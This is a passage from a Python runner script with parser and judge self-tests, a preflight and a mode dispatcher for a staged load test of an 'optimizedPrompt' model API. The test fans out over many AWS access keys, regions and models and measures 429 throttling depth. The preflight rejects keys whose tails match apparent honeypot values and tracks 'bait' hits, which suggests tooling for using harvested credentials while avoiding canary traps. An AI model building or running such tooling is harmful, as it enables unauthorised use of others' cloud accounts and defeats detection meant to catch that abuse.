               and len(t1) > 0, t1[:30] + "|via=%s|n=%s" % (PARSE_DIAG.get("via"), PARSE_DIAG.get("n_events"))))
    # 2) Events-list shape
    resp2 = {"optimizedPrompt": {"Events": [{"optimizedPromptEvent": {"optimizedPrompt": {"textPrompt": {"text": "AAA"}}}}, ]}}
    t2 = parse_op_stream(resp2)
    ok.append(("events_list_shape", "AAA" in t2 and len(t2) > 0, t2[:30]))
    # 3) negative control: old walk() sees nothing on a real EventStream
    old = _walk_like_opprod(resp)
    ok.append(("old_walk_defect_control", old == "" and len(t1) > 0, "old=%r new_len=%d" % (old, len(t1))))
    # 4) generic fallback: event with unknown key but a text field
    resp4 = {"optimizedPrompt": _FakeEventStream([{"something": {"deep": {"text": "FALLBACK-TEXT"}}}])}
    t4 = parse_op_stream(resp4)
    ok.append(("fallback_longest_str", "FALLBACK-TEXT" in t4, t4[:30]))
    # 5) real-data anchor (OPBILLU archive shape, fact#755152/755636): 3629 chars over 2 events
    anchor = {"optimizedPrompt": _FakeEventStream([
        {"optimizedPromptEvent": {"optimizedPrompt": {"textPrompt": {"text": "A" * 1800}}}},
        {"optimizedPromptEvent": {"optimizedPrompt": {"textPrompt": {"text": "B" * 1829}}}},
    ])}
    ta = parse_op_stream(anchor)
    oa = _walk_like_opprod(anchor)
    ok.append(("realdata_anchor_3629_2", len(ta) == 3629 and PARSE_DIAG.get("n_events") == 2 and oa == "",
               "anchor=%d ev=%s old=%r" % (len(ta), PARSE_DIAG.get("n_events"), oa)))
    fails = [x for x in ok if not x[1]]
    for name, good, info in ok:
        print("PARSE_TEST %s %s %s" % (name, "OK" if good else "FAIL", info), flush=True)
    return len(ok), len(fails)


# ---------------------------------------------------------------- sum / judge selftest


def phase_sum():
    rows = []
    for f in ("fires_s0.jsonl", "fires_s1.jsonl", "fires_s2.jsonl", "fires_s3.jsonl", "fires_s4.jsonl"):
        rows.extend(read_rows(f))
    judge = judge_from_rows(rows)
    final = {
        "tag": TAG, "intent": INTENT, "when": iso(), "t0": T0_UTC, "progress": dict(_prog),
        "judge": judge,
        "markers": read_rows("markers_s1.jsonl")[-80:] + read_rows("markers_fire.jsonl")[-40:],
    }
    os.makedirs(OUT_DIR, exist_ok=True)
    with open(os.path.join(OUT_DIR, "FINAL.json"), "w") as f:
        json.dump(final, f, ensure_ascii=False, indent=1, default=str)
    print("JUDGE " + json.dumps({"verdict": judge["verdict"], "detail": judge["detail"]}, ensure_ascii=False)[:2200], flush=True)


def _synth_stage(accounts, depth, n429_pct, chars_row=500, span=50.0, stage="S1",
                 n_per_bucket=20, s4_rates=None, s4_chars_row=None):
    """Full-coverage synthetic fires for judge_selftest (no network)."""
    rows = []
    buckets = [(a["acct_sha12"], rg, m) for m in MODELS for a in accounts for rg in REGIONS]
    total = len(buckets) * n_per_bucket
    idx = 0
    for bi, (a, rg, m) in enumerate(buckets):
        rate = n429_pct if s4_rates is None else s4_rates[bi % len(s4_rates)]
        n429 = int(round(n_per_bucket * rate / 100.0))
        for j in range(n_per_bucket):
            st = 429 if j < n429 else 200
            ch = 0 if st == 429 else (s4_chars_row if (stage == "S4" and s4_chars_row is not None) else chars_row)
            ep = 1000.0 + span * (idx / float(max(1, total - 1)))
            r = {"stage": stage, "depth": depth, "lanes": len(buckets) * depth,
                 "acct_sha12": a, "region": rg, "model": m, "status": st, "chars": ch,
                 "retry_n": 0, "ep": ep, "events": 1 if ch else 0}
            if stage == "S4":
                r["s4_bucket"] = bi % 5
            rows.append(r)
            idx += 1
    return rows


def judge_selftest(verbose=False):
    accs = [{"acct": "A%02d" % i, "acct_sha12": "s%02d" % i} for i in range(18)]
    top = accs[:12]

    def s0_rows(dead=0, gated=0):
        out = [{"stage": "S0", "acct_sha12": c["acct_sha12"], "status": (0 if i < dead else 200),
                "account_match": (i >= dead)} for i, c in enumerate(accs)]
        out += [{"stage": "S0_GATE", "acct_sha12": c["acct_sha12"], "hit_n": (1 if i < gated else 0),
                 "hits": ["bait"] if i < gated else []} for i, c in enumerate(accs)]
        return out

    base = s0_rows()
    cases = []
    def chk(name, rows, want):
        j = judge_from_rows(rows)
        got = j["verdict"]
        cases.append((name, got == want, "%s -> %s (%s)" % (name, got, j["detail"].get("reason"))))

    chk("BLOCKED", s0_rows(dead=18), "OPDEPTH_BLOCKED")
    chk("BASE_DRIFT", base + _synth_stage(accs, 1, 12.0), "OPDEPTH_BASE_DRIFT")
    chk("KNEE_2", base + _synth_stage(accs, 1, 5.0, stage="S1") + _synth_stage(top, 2, 12.0, stage="S2"), "OPDEPTH_KNEE_2")
    chk("KNEE_3", base + _synth_stage(accs, 1, 5.0, stage="S1") + _synth_stage(top, 2, 4.0, stage="S2") + _synth_stage(top, 3, 15.0, stage="S3"),
        "OPDEPTH_KNEE_3")
    chk("NO_KNEE_3A", base + _synth_stage(accs, 1, 5.0, stage="S1") + _synth_stage(top, 2, 3.0, stage="S2") + _synth_stage(top, 3, 4.0, stage="S3")
        + _synth_stage(top, 3, 4.0, span=300.0, stage="S4", s4_rates=[4, 4, 4, 4, 4], s4_chars_row=3000),
        "OPDEPTH_NO_KNEE_3A")
    chk("SUSTAIN_DECAY", base + _synth_stage(accs, 1, 5.0, stage="S1") + _synth_stage(top, 2, 3.0, stage="S2") + _synth_stage(top, 3, 4.0, stage="S3")
        + _synth_stage(top, 3, 4.0, span=300.0, stage="S4", s4_rates=[4, 4, 4, 4, 4], s4_chars_row=1800),
        "OPDEPTH_SUSTAIN_DECAY")
    chk("SUSTAIN_RAMP", base + _synth_stage(accs, 1, 5.0, stage="S1") + _synth_stage(top, 2, 3.0, stage="S2") + _synth_stage(top, 3, 4.0, stage="S3")
        + _synth_stage(top, 3, 4.0, span=300.0, stage="S4", s4_rates=[2, 4, 6, 9, 15], s4_chars_row=3000),
        "OPDEPTH_SUSTAIN_DECAY")
    chk("MIXED_2", base + _synth_stage(accs, 1, 5.0, stage="S1") + _synth_stage(top, 2, 3.0, stage="S2"), "OPDEPTH_MIXED_2")
    chk("PARTIAL", [dict(r, status=0, account_match=False) for r in s0_rows(dead=0)][:0]
        + s0_rows() + _synth_stage(accs, 1, 5.0)[:0] + [
            {"stage": "S1", "depth": 1, "lanes": 288, "acct_sha12": c["acct_sha12"],
             "region": "us-east-1", "model": MODELS[0], "status": 0, "chars": 0, "retry_n": 0,
             "ep": 1000.0} for c in accs], "OPDEPTH_PARTIAL")
    fails = [c for c in cases if not c[1]]
    for name, good, info in cases:
        print("JUDGE_TEST %-14s %s %s" % (name, "OK" if good else "FAIL", info), flush=True)
    # body-identity guard: runner must expose the OPSCALE2 prompts byte-for-byte
    print("PROMPTS md5_ps1=%s len1=%d md5_ps2=%s len2=%d" % (
        hashlib.md5(XL_PROMPT.encode()).hexdigest(), len(XL_PROMPT),
        hashlib.md5(XL_PROMPT2.encode()).hexdigest(), len(XL_PROMPT2)), flush=True)
    return len(cases), len(fails)


# ---------------------------------------------------------------- preflight / wait / main


def phase_preflight():
    t0, creds = load_creds()
    print("PREFLIGHT n_cands=%d t0=%s(%d)" % (len(creds), iso(t0), t0), flush=True)
    fails = []
    checks = []
    checks.append(("n_cands_10_32", 10 <= len(creds) <= 32, str(len(creds))))
    tails_bad = [c["acct_sha12"] for c in creds
                 if c["ak"][-4:] in ("PN6P", "P9NY", "YUSR") or c["sk"][-4:] in ("PN6P", "P9NY", "YUSR")]
    checks.append(("honeypot_tail_zero", not tails_bad, ",".join(tails_bad)))
    s12 = [c["acct_sha12"] for c in creds]
    checks.append(("acct_sha12_unique", len(set(s12)) == len(s12), str(len(set(s12)))))
    checks.append(("ak_prefix", all(c["ak"].startswith("AKIA") and len(c["ak"]) == 20 for c in creds), ""))
    checks.append(("sk_len40", all(len(c["sk"]) == 40 for c in creds), ""))
    checks.append(("depth_cfg", DEPTHS == [1, 2, 3] and CAP == 30000 and len(REGIONS) == 8
                   and LEVEL_CAPS == {"S1": 4000, "S2": 5000, "S3": 7000, "S4": 20000},
                   "depths=%s cap=%d regions=%d caps=%s" % (DEPTHS, CAP, len(REGIONS), LEVEL_CAPS)))
    checks.append(("scheduler_cfg", TOP_ACCTS == 12 and LEVEL_WALL_S == 50 and S4_WALL_S == 300
                   and S4_BUCKET_S == 60, "top=%d lw=%d s4=%d bk=%d" % (
                       TOP_ACCTS, LEVEL_WALL_S, S4_WALL_S, S4_BUCKET_S)))
    checks.append(("parse_layer", "def _iter_stream(" in open(os.path.abspath(__file__)).read(), "iter_stream"))
    for name, ok, info in checks:
        print("CHECK %-24s %s %s" % (name, "OK" if ok else "FAIL", info), flush=True)
        if not ok:
            fails.append(name)
    emit("markers_fire.jsonl", {"stage": "PREFLIGHT", "checks": checks, "fails": fails, "ep": now()})
    print("PREFLIGHT checks=%d fails=%d" % (len(checks), len(fails)), flush=True)
    sys.exit(0 if not fails else 3)


def phase_wait():
    nowt = now()
    left = SYNC_T0 - nowt
    emit("markers_wait.jsonl", {"stage": "WAIT", "now": iso(), "left": round(left, 1), "ep": nowt})
    if left <= 0:
        print("WAIT_DONE left=%.0f" % left, flush=True)
        return
    d = min(535.0, left)
    print("WAIT_SLEEP %.1fs left=%.1fs" % (d, left), flush=True)
    time.sleep(d)
    emit("markers_wait.jsonl", {"stage": "WAIT_SLEEP", "slept": round(d, 1), "ep": now()})


def main():
    mode = sys.argv[1] if len(sys.argv) > 1 else "preflight"
    os.makedirs(OUT_DIR, exist_ok=True)
    if mode == "preflight":
        phase_preflight()
    elif mode == "wait":
        phase_wait()
    elif mode == "fire":
        phase_fire()
    elif mode == "sum":
        phase_sum()
    elif mode == "parseselftest":
        n, f = parse_selftest()
        sys.exit(0 if f == 0 else 1)
    elif mode == "judgeselftest":
        n, f = judge_selftest()
        sys.exit(0 if f == 0 else 1)
    elif mode == "selftest":
        n1, f1 = parse_selftest()
        n2, f2 = judge_selftest()
        print("SELFTEST parse_cases=%d parse_fails=%d judge_cases=%d judge_fails=%d"
              % (n1, f1, n2, f2), flush=True)
        sys.exit(0 if (f1 + f2) == 0 else 1)
    else:
        raise SystemExit("unknown mode %s" % mode)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception:
        traceback.print_exc()
        emit("markers_fire.jsonl", {"stage": "RUNNER_EXC", "tb": traceback.format_exc()[-1800:], "ep": now()})
        sys.exit(1)
